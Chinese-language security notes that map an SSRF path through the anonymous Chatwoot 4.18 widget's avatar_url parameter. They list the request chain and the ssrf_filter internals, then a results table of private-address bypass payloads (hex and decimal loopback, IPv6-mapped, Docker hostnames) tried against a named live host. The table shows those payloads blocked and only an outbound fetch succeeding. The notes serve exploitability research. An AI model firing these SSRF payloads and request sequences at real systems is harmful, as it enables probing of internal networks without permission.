# Chatwoot 4.18 匿名 widget avatar_url SSRF：可利用边界实测

## 请求链
```
GET  /widget?website_token=<public token>                        -> 200, window.authToken=<JWT>
PATCH /api/v1/widget/contact?website_token=<token>
      X-Auth-Token: <JWT>
      {"avatar_url":"http://<vps>/a.png?x=<uniq>"}               -> 200 {"id":<contact>}
（异步）Avatar::AvatarFromUrlJob -> SafeFetch.fetch -> ssrf_filter -> GET <vps>/a.png
POST /api/v1/widget/messages?website_token=<token>               -> 200
      sender.thumbnail = /rails/active_storage/representations/redirect/...（非空=成功附着）
```

## 源码链路（chatwoot v4.18.0）
- `api/v1/widget/contacts_controller.rb` permitted params 含 `:avatar_url`
- `ContactIdentifyAction#enqueue_avatar_job` → `Avatar::AvatarFromUrlJob`
- `lib/safe_fetch.rb`: `allow_private_network?` = ENV `SAFE_FETCH_ALLOW_PRIVATE_NETWORK`，默认 false
- `lib/safe_fetch/fetcher.rb`: 走 `SsrfFilter.public_send(method, url, ...)`，并 `validate_content_type!`
- `app/models/concerns/avatarable.rb`: `ALLOWED_AVATAR_CONTENT_TYPES = %w[image/jpeg image/png image/gif image/webp]`
- Gemfile.lock: `ssrf_filter 1.5.0`

## ssrf_filter 1.5.0 关键实现
```ruby
ip_addresses   = resolver.call(hostname)                       # Resolv.getaddresses
public_addresses = ip_addresses.reject(&method(:unsafe_ip_address?))
raise PrivateIPAddress if public_addresses.empty?
...
http_options = (options[:http_options] || {}).merge(
  use_ssl: uri.scheme == 'https',
  ipaddr: public_addresses.sample.to_s                        # 连接目标被钉死
)
Net::HTTP.start(uri.hostname, uri.port, **http_options) { ... }
```
- 连接使用的是**已校验的公网 IP**，Net::HTTP 不再自行解析 → DNS rebinding/TOCTOU 无效。
- `IPV4_BLACKLIST`: 0.0.0.0/8, 10/8, 100.64/10, 127/8, 169.254/16, 172.16/12, 192.0.0/24, 192.0.2/24, 192.168/16, 198.18/15, 198.51.100/24, 203.0.113/24, 224/4, 240/4, 255.255.255.255；并生成每段的 IPv4-compatible / IPv4-mapped / IPv4-translated / NAT64 well-known 的 IPv6 掩码段。
- 重定向：每一跳重新 `URI(url)` + 解析 + 校验。
- 请求头 CRLF 注入由 `validate_request` 拒绝。

## 实测矩阵（2026-11-04，support.ex5.com）
| avatar_url | 结果 |
|---|---|
| http://134.122.169.32:18089/apple-icon.png?x=exploit1 | ✅ thumbnail 非空；VPS 日志源 IP 195.201.80.13 |
| http://172.17.0.1:3000/... | ❌ |
| http://rails:3000/... | ❌ |
| http://127.0.0.1:3000/... | ❌ |
| http://host.docker.internal:3000/... | ❌ |
| http://[::1]:3000/... | ❌ |
| http://[::ffff:127.0.0.1]:3000/... | ❌ |
| http://0x7f000001:3000/... | ❌ |
| http://2130706433:3000/... | ❌ |
| http://195.201.80.13:80/... | ❌ |
| http://195.201.80.13:3000/... | ❌ |
| https://support.ex5.com/android-icon-96x96.png | ❌（平台侧直连 200 image/png） |

## 判据/坑
- 只看 `additional_attributes.avatar_url_hash/last_avatar_sync_at` 更新**不能**证明取回成功（ensure 阶段无论成败都写）；必须用 `sender.thumbnail` 或自建 VPS 访问日志做正控。
- 每个 contact 有 1 分钟 avatar 同步窗口 + 同 URL hash 去重；每次测试重新 GET /widget 取新 token 即新 contact。
- 自身公网域名失败不一定是私网拦截：Cloudflare 对 Ruby UA/非浏览器请求可能返回非图片 → content-type 校验失败。区分方法是直接打公网 IP:port 与私网 IP，并配合源码判据。
- 图片内容类型白名单仅 raster，别把这条链当 SVG/HTML 存储型 XSS 用。
